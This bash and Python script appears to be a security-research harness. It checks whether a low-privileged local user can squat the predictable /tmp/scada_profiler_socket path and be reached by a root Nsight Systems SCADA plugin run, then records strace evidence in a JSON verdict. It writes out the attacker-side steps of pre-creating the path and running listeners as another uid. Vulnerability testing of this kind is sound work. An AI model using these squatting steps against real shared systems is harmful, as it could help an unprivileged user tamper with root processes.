#!/usr/bin/env bash
set -u -o pipefail

: "${NSYS_BIN:?NSYS_BIN is required}"
: "${NSYS_EXTRACT_DIR:?NSYS_EXTRACT_DIR is required}"
: "${NSYS_IDENTITY_FILE:?NSYS_IDENTITY_FILE is required}"

ROOT_DIR="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"
EVIDENCE_DIR="$ROOT_DIR/evidence"
RUNTIME_DIR="$EVIDENCE_DIR/runtime"
TRACE_DIR="$RUNTIME_DIR/strace"
LOG_DIR="$RUNTIME_DIR/logs"
LISTENER_DIR="$RUNTIME_DIR/listeners"
RESULT_PATH="$EVIDENCE_DIR/RESULT.json"
SOCKET_PATH=/tmp/scada_profiler_socket
mkdir -p "$TRACE_DIR" "$LOG_DIR" "$LISTENER_DIR"
chmod 0777 "$LISTENER_DIR"
rm -f "$RESULT_PATH" "$RUNTIME_DIR/commands.tsv"

capture() {
  local name="$1"; shift
  timeout 25s "$@" >"$LOG_DIR/${name}.stdout" 2>"$LOG_DIR/${name}.stderr"
  local rc=$?
  printf '%s\t%s\t' "$name" "$rc" >>"$RUNTIME_DIR/commands.tsv"
  printf '%q ' "$@" >>"$RUNTIME_DIR/commands.tsv"
  printf '\n' >>"$RUNTIME_DIR/commands.tsv"
  printf '%s' "$rc" >"$LOG_DIR/${name}.rc"
  return 0
}

trace_root() {
  local name="$1"; shift
  timeout 30s sudo -n strace -ff -s 1024 -yy \
    -e trace=network,file,process -o "$TRACE_DIR/${name}" \
    "$@" >"$LOG_DIR/${name}.stdout" 2>"$LOG_DIR/${name}.stderr"
  local rc=$?
  printf '%s\t%s\t' "$name" "$rc" >>"$RUNTIME_DIR/commands.tsv"
  printf '%q ' "$@" >>"$RUNTIME_DIR/commands.tsv"
  printf '\n' >>"$RUNTIME_DIR/commands.tsv"
  printf '%s' "$rc" >"$LOG_DIR/${name}.rc"
  return 0
}

path_state() {
  local label="$1"
  {
    echo "label=$label"
    date -u +%Y-%m-%dT%H:%M:%SZ
    if [[ -e "$SOCKET_PATH" || -L "$SOCKET_PATH" ]]; then
      stat -Lc 'follow:type=%F mode=%a uid=%u gid=%g inode=%i size=%s' "$SOCKET_PATH" 2>&1 || true
      stat -c 'link:type=%F mode=%a uid=%u gid=%g inode=%i size=%s target=%N' "$SOCKET_PATH" 2>&1 || true
      file -L "$SOCKET_PATH" 2>&1 || true
    else
      echo absent
    fi
  } >"$RUNTIME_DIR/path-${label}.txt"
}

cleanup_case() {
  sudo -n rm -f /tmp/nsys-scada-output* "$SOCKET_PATH" 2>/dev/null || true
}

mapfile -t scada_candidates < <(find "$NSYS_EXTRACT_DIR" -type f -path '*/plugins/scada_metrics/scada_metrics' -perm /111 -print | sort)
SCADA_BIN="${scada_candidates[0]:-}"
printf '%s\n' "$SCADA_BIN" >"$RUNTIME_DIR/scada-binary-path.txt"
if [[ "${#scada_candidates[@]}" -ne 1 ]]; then
  printf 'Expected exactly one scada_metrics executable; found %s\n' "${#scada_candidates[@]}" >"$LOG_DIR/discovery-error.txt"
  printf '%s\n' "${scada_candidates[@]:-<none>}" >>"$LOG_DIR/discovery-error.txt"
fi
if [[ -n "$SCADA_BIN" && -f "$SCADA_BIN" ]]; then
  sha256sum "$SCADA_BIN" >"$RUNTIME_DIR/scada-binary-sha256.txt"
  file "$SCADA_BIN" >"$RUNTIME_DIR/scada-binary-file.txt"
  readelf -n "$SCADA_BIN" >"$RUNTIME_DIR/scada-binary-notes.txt" 2>&1 || true
  ldd "$SCADA_BIN" >"$RUNTIME_DIR/scada-binary-ldd.txt" 2>&1 || true
  strings -a -n 4 "$SCADA_BIN" >"$RUNTIME_DIR/scada-binary-strings.txt"
fi
cp "$NSYS_IDENTITY_FILE" "$RUNTIME_DIR/nsys-identity.json"
"$NSYS_BIN" --version >"$RUNTIME_DIR/nsys-version.txt" 2>&1 || true

capture plugins-list "$NSYS_BIN" plugins list
capture plugins-help "$NSYS_BIN" plugins --help
capture plugins-info-scada "$NSYS_BIN" plugins info scada_metrics
if [[ -n "$SCADA_BIN" && -x "$SCADA_BIN" ]]; then
  capture scada-direct-help "$SCADA_BIN" --help
  capture scada-direct-noargs "$SCADA_BIN"
  cleanup_case
  trace_root scada-direct-noargs-trace "$SCADA_BIN"
  cleanup_case
fi

PROFILE=(
  "$NSYS_BIN" profile
  --force-overwrite=true
  --output=/tmp/nsys-scada-output
  --trace=none
  --sample=none
  --cpuctxsw=none
  --duration=3
  --enable=scada_metrics
  /bin/sleep 1
)

cleanup_case
path_state baseline-before
trace_root nsys-baseline "${PROFILE[@]}"
path_state baseline-after
cleanup_case

STREAM_READY="$LISTENER_DIR/stream.ready"
rm -f "$STREAM_READY" "$LISTENER_DIR/stream.json"
sudo -n setpriv --reuid=2001 --regid=2001 --clear-groups \
  python3 "$ROOT_DIR/socket_probe.py" --mode stream --path "$SOCKET_PATH" \
  --log "$LISTENER_DIR/stream.json" --ready "$STREAM_READY" --timeout 25 &
STREAM_PID=$!
for _ in $(seq 1 100); do [[ -e "$STREAM_READY" ]] && break; sleep 0.05; done
path_state attacker-stream-before
trace_root nsys-attacker-stream "${PROFILE[@]}"
path_state attacker-stream-after
wait "$STREAM_PID" || true
cleanup_case

DGRAM_READY="$LISTENER_DIR/dgram.ready"
rm -f "$DGRAM_READY" "$LISTENER_DIR/dgram.json"
sudo -n setpriv --reuid=2001 --regid=2001 --clear-groups \
  python3 "$ROOT_DIR/socket_probe.py" --mode dgram --path "$SOCKET_PATH" \
  --log "$LISTENER_DIR/dgram.json" --ready "$DGRAM_READY" --timeout 25 &
DGRAM_PID=$!
for _ in $(seq 1 100); do [[ -e "$DGRAM_READY" ]] && break; sleep 0.05; done
path_state attacker-dgram-before
trace_root nsys-attacker-dgram "${PROFILE[@]}"
path_state attacker-dgram-after
wait "$DGRAM_PID" || true
cleanup_case

sudo -n setpriv --reuid=2001 --regid=2001 --clear-groups bash -c \
  'umask 000; : > /tmp/scada_profiler_socket; chmod 0666 /tmp/scada_profiler_socket'
path_state attacker-file-before
trace_root nsys-attacker-file "${PROFILE[@]}"
path_state attacker-file-after
cleanup_case

ROOT_READY="$LISTENER_DIR/root-stream.ready"
rm -f "$ROOT_READY" "$LISTENER_DIR/root-stream.json"
sudo -n python3 "$ROOT_DIR/socket_probe.py" --mode stream --path "$SOCKET_PATH" \
  --log "$LISTENER_DIR/root-stream.json" --ready "$ROOT_READY" --timeout 25 &
ROOT_PID=$!
for _ in $(seq 1 100); do [[ -e "$ROOT_READY" ]] && break; sleep 0.05; done
path_state root-stream-before
trace_root nsys-root-stream "${PROFILE[@]}"
path_state root-stream-after
wait "$ROOT_PID" || true
cleanup_case

export EVIDENCE_DIR RUNTIME_DIR TRACE_DIR LOG_DIR LISTENER_DIR RESULT_PATH SOCKET_PATH SCADA_BIN
python3 - <<'PY'
from __future__ import annotations
import hashlib, json, os, pathlib, time
from typing import Any

runtime = pathlib.Path(os.environ['RUNTIME_DIR'])
trace_dir = pathlib.Path(os.environ['TRACE_DIR'])
log_dir = pathlib.Path(os.environ['LOG_DIR'])
listener_dir = pathlib.Path(os.environ['LISTENER_DIR'])
result_path = pathlib.Path(os.environ['RESULT_PATH'])
scada_bin = pathlib.Path(os.environ['SCADA_BIN']) if os.environ.get('SCADA_BIN') else None

def text(path: pathlib.Path) -> str:
    try:
        return path.read_text(encoding='utf-8', errors='replace')
    except FileNotFoundError:
        return ''

def obj(path: pathlib.Path) -> dict[str, Any] | None:
    try:
        return json.loads(text(path))
    except Exception:
        return None

def digest(path: pathlib.Path | None) -> str | None:
    if path is None or not path.is_file():
        return None
    h=hashlib.sha256()
    with path.open('rb') as f:
        for chunk in iter(lambda:f.read(1048576), b''):
            h.update(chunk)
    return h.hexdigest()

commands={}
for p in sorted(log_dir.glob('*.rc')):
    name=p.stem
    try: rc=int(text(p).strip())
    except ValueError: rc=None
    commands[name]={
        'rc':rc,
        'stdout':text(log_dir/f'{name}.stdout')[-12000:],
        'stderr':text(log_dir/f'{name}.stderr')[-12000:],
    }

traces={}
for name in ('nsys-baseline','nsys-attacker-stream','nsys-attacker-dgram','nsys-attacker-file','nsys-root-stream'):
    files=sorted(trace_dir.glob(name+'*'))
    body=''.join(text(p) for p in files)
    lines=[line for line in body.splitlines() if 'scada_profiler_socket' in line]
    traces[name]={
        'files':[p.name for p in files],
        'socket_lines':lines[-500:],
        'connect':any('connect(' in line for line in lines),
        'bind':any('bind(' in line for line in lines),
        'unlink':any('unlink' in line for line in lines),
        'eaddrinuse':any('EADDRINUSE' in line for line in lines),
        'eacces':any(('EACCES' in line or 'EPERM' in line) for line in lines),
    }

listeners={name:obj(listener_dir/f'{name}.json') for name in ('stream','dgram','root-stream')}
attacker_interaction=any(bool((listeners.get(name) or {}).get('accepted')) for name in ('stream','dgram'))
root_peer=any(((listeners.get(name) or {}).get('peer') or {}).get('uid') == 0 for name in ('stream','dgram'))
attacker_block=any(traces[name][key] for name in ('nsys-attacker-stream','nsys-attacker-dgram','nsys-attacker-file') for key in ('eaddrinuse','eacces'))
plugin_text=' '.join((commands.get(name,{}).get('stdout','')+' '+commands.get(name,{}).get('stderr','')) for name in ('plugins-list','plugins-help','plugins-info-scada'))
plugin_discoverable='scada' in plugin_text.lower()
profile_text=' '.join((commands.get(name,{}).get('stdout','')+' '+commands.get(name,{}).get('stderr','')) for name in ('nsys-baseline','nsys-attacker-stream','nsys-attacker-dgram','nsys-attacker-file','nsys-root-stream'))
profile_accepted=not ('unknown option' in profile_text.lower() and 'enable' in profile_text.lower())

if attacker_interaction and root_peer:
    verdict='LOW_PRIVILEGED_SOCKET_REACHED_BY_ROOT_NSYS'
    technical=True
elif attacker_block:
    verdict='LOW_PRIVILEGED_PRECREATION_AFFECTS_ROOT_PLUGIN_STARTUP_ONLY'
    technical=True
elif any(t['socket_lines'] for t in traces.values()):
    verdict='SCADA_SOCKET_PATH_REACHED_WITHOUT_LOW_PRIVILEGED_PEER_ACCEPTANCE'
    technical=True
elif plugin_discoverable or profile_accepted:
    verdict='PLUGIN_REACHABLE_BUT_SOCKET_PATH_NOT_OBSERVED'
    technical=False
else:
    verdict='PLUGIN_NOT_REACHABLE_OR_CONFIGURATION_REQUIRED'
    technical=False

result={
    'schema':'nsys-scada-socket-km1/v1',
    'instruction_version':'v2.0-KM1',
    'generated_utc':time.strftime('%Y-%m-%dT%H:%M:%SZ', time.gmtime()),
    'research_question':'Can a low-privileged local user control /tmp/scada_profiler_socket and be trusted or reached by an authentic root Nsight Systems 2026.6.1 SCADA metrics plugin execution?',
    'product_identity':obj(runtime/'nsys-identity.json'),
    'scada_binary':{'path':str(scada_bin) if scada_bin else None,'sha256':digest(scada_bin)},
    'commands':commands,
    'listeners':listeners,
    'traces':traces,
    'plugin_discoverable':plugin_discoverable,
    'profile_accepted_enable_option':profile_accepted,
    'technical_validation':technical,
    'separate_authority_signal':bool(attacker_interaction and root_peer),
    'protected_effect_demonstrated':False,
    'scope_changed_demonstrated':False,
    'cvss':None,
    'bounty_qualification':'NOT_QUALIFIED',
    'promotion_status':'NOT_PROMOTED',
    'verdict':verdict,
    'limitations':[
        'A connection or startup failure alone does not prove protected confidentiality, integrity, or availability impact.',
        'No CVSS or Scope Changed claim is made without a distinct protected effect.',
        'The test uses only local synthetic Unix-domain sockets on an ephemeral GitHub-hosted runner.',
    ],
}
result_path.write_text(json.dumps(result,indent=2,sort_keys=True)+'\n',encoding='utf-8')
print(json.dumps({k:result[k] for k in ('verdict','technical_validation','separate_authority_signal','protected_effect_demonstrated','promotion_status')},indent=2,sort_keys=True))
PY

sha256sum "$RESULT_PATH"
exit 0
